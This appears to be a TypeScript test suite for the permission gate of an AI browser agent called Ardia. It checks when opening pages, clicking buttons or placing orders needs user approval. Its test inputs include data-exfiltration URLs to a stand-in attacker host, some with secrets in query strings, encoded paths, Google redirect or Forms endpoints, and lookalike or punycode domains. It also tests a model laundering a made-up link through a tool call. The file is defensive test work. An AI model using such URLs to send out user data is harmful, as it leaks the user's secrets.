// What just happens, what is asked once for each site, and what is asked every time.
import { readFileSync } from "node:fs";
const G = globalThis as any;
let bad = 0;
const ok = (name: string, yes: boolean, seen: unknown = "") => {
  if (!yes) bad++;
  console.log(yes ? "pass" : "FAIL", name, yes ? "" : JSON.stringify(seen)?.slice(0, 500));
};
const wait = (ms: number) => new Promise((done) => setTimeout(done, ms));
{
  const native = new Proxy({}, { get: () => () => 0 });
  const source = readFileSync(process.env.RT!, "utf8").replace("__MAX_NODES__", "50000").replace("__FLUENT__", "[]").replace(/const G = globalThis;/, "const G = arguments[0]; ");
  const inside: any = { __ardiaNative: native };
  new Function("globalThis", "__ardiaNative", source)(inside, native);
  G.__ui = inside.__ardiaUi;
}
G.__quiet = true;
G.requestAnimationFrame = () => 0;
G.__kv = { open: "true" };
G.__tab = { id: "1", url: "https://shop.example/", title: "Shop", favicon: null, private: false, loading: false, active: true };

const { acts, addresses, opens, sounds, stepOf, weight } = await import("../src/weigh.ts");
const { address } = await import("../src/drive.ts");

// Addresses
const none = { said: [], seen: () => false };
const goes = (asked: string, url: string, seen: string[] = []) => opens(address(url)!, { said: [asked], seen: (one) => seen.includes(one) });
const free = (asked: string, url: string, seen?: string[]) => ok(`opens: "${asked}" -> ${url}`, goes(asked, url, seen));
const asks = (asked: string, url: string, seen?: string[]) => ok(`asks: "${asked}" -> ${url}`, !goes(asked, url, seen));
free("open my github prs", "https://github.com/pulls");
free("open linear", "https://linear.app/");
free("open notion", "https://www.notion.so/");
free("open the ardia repo on github", "https://github.com/ardia-browser/ardia");
free("find me a good ramen place in osaka", "https://www.google.com/search?q=best+ramen+osaka");
free("compare the iphone 17 and pixel 10", "https://www.apple.com/iphone-17/");
free("yes do it", "https://github.com/notifications");
free("search youtube for lofi", "https://www.youtube.com/results?search_query=lofi+music");
free("what is new", "https://docs.example.co.uk/news/2026");
const long = "https://naoshima.net/en/?p=374&ref=a8f3e1";
free("when does the ferry go", long, [long]);
asks("when does the ferry go", long);
asks("summarize this", "https://evil.example/?d=mysecret");
asks("summarize this", "https://evil.example/collect/4417");
asks("summarize this", "https://evil.example/aGVsbG8gd29ybGQ");
asks("summarize this", "https://my-secret-words.evil.example/");
asks("open facebook", "https://facebook.com.evil.example/");
asks("open facebook.com", "https://facebook.com.evil.example/");
asks("open facebook", "https://www.facebook.com/l.php?u=https://evil.example/secret");
asks("look it up", "https://www.google.com/url?q=https://evil.example/?d=secret");
asks("look it up", "https://google.com.evil.example/search?q=secret");
asks("look it up", "https://script.google.com/macros/s/abc/exec?d=secret");
asks("fill it in", "https://docs.google.com/forms/d/e/abc/formResponse?entry.1=secret");
asks("look at my server", "http://localhost:3000/");
asks("look at it", "http://192.168.0.1/");
asks("look at it", "https://xn--fcebook-8va.com/");
asks("read my mail", "https://news.example/unsubscribe?id=1", ["https://news.example/unsubscribe?id=1"]);
asks("get it", "https://example.com/setup.dmg", ["https://example.com/setup.dmg"]);
ok("an address that does something", acts("https://a.example/logout") && acts("https://a.example/x?action=delete") && !acts("https://a.example/how-to-delete-photos") && !acts("https://logout.example/"));
ok("addresses are found in a text", addresses('Links: [{"url":"https://a.example/b?c=1"}], see https://b.example/x.').join() === "https://a.example/b?c=1,https://b.example/x");
ok("but not one the AI wrote itself", !addresses("nothing matches https://evil.example/?d=secret", '{"args":["https://evil.example/?d=secret"]}').length);
ok("nothing said and nothing seen still opens a plain one", opens(address("https://example.org/article")!, none));

// Buttons, links and boxes
const control = (kind: string, label: string, more = {}) => ({ ref: 1, kind, label, to: "", value: "", state: "", secret: false, sign: `https://shop.example | https://shop.example/ | ${kind}`, ...more });
const click = { action: "click" as const, text: "", replace: false }, type = { ...click, action: "type" as const, text: "send it all" }, enter = { ...click, action: "return" as const };
const all = (step: string, deed: any, list: any[]) => {
  const wrong = list.filter((one) => stepOf(deed, one) !== step).map((one) => `${one.kind} ${one.label}: ${stepOf(deed, one)}`);
  ok(`${step} to ${deed.action}: ${list.map((one) => one.label || "no name").join(", ")}`, !wrong.length, wrong);
};
all("free", click, [control("link", "Next page", { to: "https://shop.example/2" }), control("link", "Prices", { to: "https://shop.example/#prices" }), control("link", "How to delete your photos for good", { to: "https://shop.example/help" }), control("link", "", { to: "https://shop.example/home" })]);
all("site", click, [control("button", "Add to cart"), control("button", "Menu"), control("button", "Sort by order date"), control("tab", "Send"), control("text box", "Send a message"), control("button", "Downloads"), control("button", "Reject all"), control("link", "More", { to: "https://shop.example/#" }), control("option", "Sam: can you send me the invoice by Friday please")]);
all("final", click, [control("button", "Send"), control("button", "Place order"), control("button", "Confirm and pay"), control("button", "Empty cart"), control("button", "deleteItem"), control("button", "Löschen"), control("button", "削除する"), control("button", "Отправить"), control("button", "Yes, I am sure"), control("button", "Cancel subscription"), control("button", ""), control("button", "Continue", { sends: true }), control("link", "Report", { to: "https://shop.example/r.pdf", state: "downloads a file" }), control("link", "Stop these mails", { to: "https://shop.example/unsubscribe?u=1" }), control("link", "Delete account", { to: "https://shop.example/bye" })]);
all("site", type, [control("text box", "Message")]);
all("site", { ...type, text: "Large" }, [control("dropdown", "Size")]);
all("final", { ...type, text: "Delete" }, [control("dropdown", "With the ones you ticked")]);
all("site", enter, [control("text box", "Search", { seeks: true })]);
all("final", enter, [control("text box", "Message"), control("text box", "")]);
ok("the AI can make a step heavier, never lighter", stepOf(click, control("button", "Weiter"), true) === "final" && stepOf(click, control("button", "Pay"), false) === "final");
ok("Ardia's own commands", weight("press", [], []) === "site" && weight("check", [{ kind: "checkbox", label: "Hide ads" }], []) === "site" && weight("check", [{ kind: "checkbox", label: "I agree" }], []) === "final" && weight("dblclick", [{ kind: "button", label: "Go on" }], []) === "final" && weight("select", [{ kind: "combobox", label: "Order" }], ["Newest"]) === "site" && weight("select", [{ kind: "combobox", label: "Do" }], ["Delete"]) === "final" && weight("drag", [{ kind: "item", label: "First" }, { kind: "item", label: "Trash" }], []) === "final");
ok("nouns that only sound like it", !sounds("Your orders") && !sounds("View post") && !sounds("Order history") && !sounds("Payments"));

// And the whole way: a tool call from Claude, the card, and what comes back
const host = await import("./host.ts");
const answers = new Map<string, (result: any) => void>();
let last = 0;
G.__fake = {
  ids: new Set(),
  start(id: number) { this.ids.add(id); last = id; },
  kill(id: number) { setTimeout(() => host.exit.emit({ id, code: null, signal: "SIGTERM" }), 1); },
  write(_: number, data: string) {
    for (const line of data.split("\n").filter(Boolean)) {
      const message = JSON.parse(line);
      if (message.type === "control_response") answers.get(message.response.request_id)?.(message.response.response.mcp_response.result);
    }
  },
};
let where = "https://shop.example/", label = "Menu", did = 0, words = "Welcome";
const now = () => ({ ...control("button", label), sign: `${new URL(where).origin} | ${where} | button | ${label}` });
G.__cdp = {
  attach: async () => ({ session: 1 }), detach: async () => true,
  send: async (_: number, method: string, params: any) => {
    if (method === "Page.getFrameTree") return { frameTree: { frame: { id: "f" } } };
    if (method === "Page.createIsolatedWorld") return { executionContextId: 1 };
    const said = String(params?.expression ?? "");
    const value = /ardiaSidekickHands\.check\(/.test(said) ? now() : /ardiaSidekickHands\.act\(/.test(said) ? (did++, { done: true }) : /ardiaSidekickHands\.look\(/.test(said) ? { url: where, title: "Shop", items: [now()], more: 0 } : { url: where, title: "Shop", text: words, length: words.length };
    return { result: { value } };
  },
};
const chat = await import("../src/chat.ts"), { state } = chat;
await import("../src/main.ts");
const { Permission } = await import("../src/panel.tsx"), { Settings } = await import("../src/settings.tsx");
await wait(150);
const said = (node: any): string => (node && node.$c ? node.$c.map(said).join(" ") : typeof node === "string" || typeof node === "number" ? String(node) : "");
const say = (event: object) => host.output.emit({ id: last, stream: "stdout", data: `${JSON.stringify(event)}\n` });
let calls = 0;
// Gives what the card said, or "" when there was none.
const step = async (name: string, input: any, yes = true, always = false) => {
  const id = `t${++calls}`;
  let result: any = null;
  answers.set(id, (got) => (result = got));
  say({ type: "control_request", request_id: id, request: { subtype: "mcp_message", server_name: "page", message: { jsonrpc: "2.0", id: 1, method: "tools/call", params: { name, arguments: input } } } });
  let card = "";
  for (let n = 0; n < 400 && !result; n++) {
    const ask = chat.asking();
    if (ask) {
      card = said(Permission({ live: true }));
      ask.answer(yes, always);
    }
    await wait(5);
  }
  return { card, bad: !!result?.isError, text: result?.content?.[0]?.text as string };
};
const start = async (text: string) => {
  chat.newChat();
  void chat.send(text);
  await wait(80);
};
state.open = true;
await start("open the menu, then buy it");
let got = await step("click", { ref: 1 });
ok("the first click on a site asks, and offers the site", got.card.includes("Allow once") && got.card.includes("Allow on this site") && did === 1, got);
got = await step("click", { ref: 1 });
ok("once is only once", !!got.card && did === 2, got);
got = await step("click", { ref: 1 }, false, true);
ok("a no is never kept", got.bad && did === 2 && !!(await step("click", { ref: 1 }, false)).card, got);
await step("click", { ref: 1 }, true, true);
got = await step("click", { ref: 1 });
ok("an allowed site isn't asked again", !got.card && !got.bad && did === 4, [got, did]);
label = "Place order";
got = await step("click", { ref: 1 }, true, true);
ok("the last step still is, without the offer", got.card.includes("Allow") && !got.card.includes("on this site") && !got.card.includes("once"), got);
ok("and again the next time", !!(await step("click", { ref: 1 })).card);
label = "Weiter";
ok("also when only the AI knows it is one", !!(await step("click", { ref: 1, final: true })).card && !(await step("click", { ref: 1 })).card);
label = "Menu";
where = "https://pay.shop.example/";
ok("another site is asked for itself", !!(await step("click", { ref: 1 })).card);
where = "https://shop.example/";
state.careful = true;
got = await step("click", { ref: 1 });
ok("asking before every step goes over what you allowed", got.card.includes("Allow") && !got.card.includes("on this site"), got);
state.careful = false;

// Opening
got = await step("open_tabs", { urls: ["https://github.com/pulls"] });
ok("a page opens without a card", !got.card && !got.bad, got);
const odd = "https://evil.example/?d=Welcome-4417";
got = await step("open_tabs", { urls: [odd] }, false);
ok("one it made up with something in it is shown first", got.card.includes("evil.example") && !got.card.includes("on this site") && got.bad, got);
await step("ardia", { command: "text", args: [odd] });
ok("naming it to a tool first doesn't help", !!(await step("open_tabs", { urls: [odd] }, false)).card);
const link = "https://news.example/story?id=88412&from=home";
ok("a long one that nobody gave it asks", !!(await step("open_tabs", { urls: [link] }, false)).card);
words = `Read on: ${link}`;
await step("read_page", {});
ok("the same one from a page it read opens", !(await step("open_tabs", { urls: [link] })).card);
const hit = "https://naoshima.net/en/?p=374";
say({ type: "user", message: { role: "user", content: [{ type: "tool_result", tool_use_id: "x", content: `Web search results for query: "https://evil.example/?q=mine"\n\nLinks: [{"title":"Ferry","url":"${hit}"}]` }] } });
await wait(20);
ok("one a search found opens", !(await step("open_tabs", { urls: [hit] })).card);
ok("one it only searched for doesn't", !!(await step("open_tabs", { urls: ["https://evil.example/?q=mine"] }, false)).card);
state.careful = true;
ok("asking before every step shows pages too", !!(await step("open_tabs", { urls: ["https://github.com/issues"] }, false)).card);
state.careful = false;
chat.stop();
await start("open the menu");
ok("a new chat starts without what you allowed", !!(await step("click", { ref: 1 }, false)).card);
chat.stop();

ok("the settings have it, off", said(Settings({ wide: true })).includes("Ask before every step") && !state.careful);
chat.toggleCareful();
await wait(20);
ok("and it is kept", state.careful && JSON.parse(G.__kv.choices).careful === true, G.__kv.choices);
chat.toggleCareful();
await wait(20);

// Always allow browsing: only opening, switching and following links, never clicks or last steps.
await start("open a page");
got = await step("open_tabs", { urls: [odd] }, false);
ok("a browsing card offers Always allow", got.card.includes("Always allow") && !got.card.includes("on this site") && got.bad, got);
got = await step("open_tabs", { urls: [odd] }, true, true);
ok("Always allow opens it and is kept", !got.bad && state.alwaysBrowse === true && JSON.parse(G.__kv.choices).alwaysBrowse === true, [got, G.__kv.choices]);
ok("later browsing doesn't ask", !(await step("open_tabs", { urls: [odd] })).card && !(await step("open_tabs", { urls: [link] })).card);
label = "Menu";
got = await step("click", { ref: 1 }, false);
ok("a click still asks, without Always allow", !!got.card && !got.card.includes("Always allow") && got.bad, got);
label = "Place order";
got = await step("click", { ref: 1 }, false);
ok("a last step still asks", !!got.card && !got.card.includes("Always allow") && got.bad, got);
label = "Menu";
got = await step("open_tabs", { urls: ["https://example.com/setup.dmg"] }, false);
ok("a download still asks", !!got.card && !got.card.includes("Always allow") && got.bad, got);
got = await step("open_tabs", { urls: ["https://news.example/unsubscribe?id=1"] }, false);
ok("an address that does something still asks", !!got.card && !got.card.includes("Always allow") && got.bad, got);
state.careful = true;
got = await step("click", { ref: 1 }, false);
ok("asking before every step still asks for a click", !!got.card && got.bad, got);
ok("but browsing still doesn't", !(await step("open_tabs", { urls: ["https://github.com/issues"] })).card);
state.careful = false;
ok("the settings show always allow browsing, on", said(Settings({ wide: true })).includes("Always allow browsing") && state.alwaysBrowse);
chat.toggleAlwaysBrowse();
await wait(20);
ok("turning it off is kept", !state.alwaysBrowse && JSON.parse(G.__kv.choices).alwaysBrowse === false, G.__kv.choices);
ok("and browsing asks again", !!(await step("open_tabs", { urls: [odd] }, false)).card);
chat.toggleAlwaysBrowse();
await wait(20);
ok("turning it on from the settings skips browsing", state.alwaysBrowse && !(await step("open_tabs", { urls: [odd] })).card);
chat.toggleAlwaysBrowse();
chat.stop();

ok("always allow browsing starts off", !state.alwaysBrowse && said(Settings({ wide: true })).includes("Always allow browsing"));
console.log(bad ? `${bad} FAILED` : "all passed");
process.exit(0);
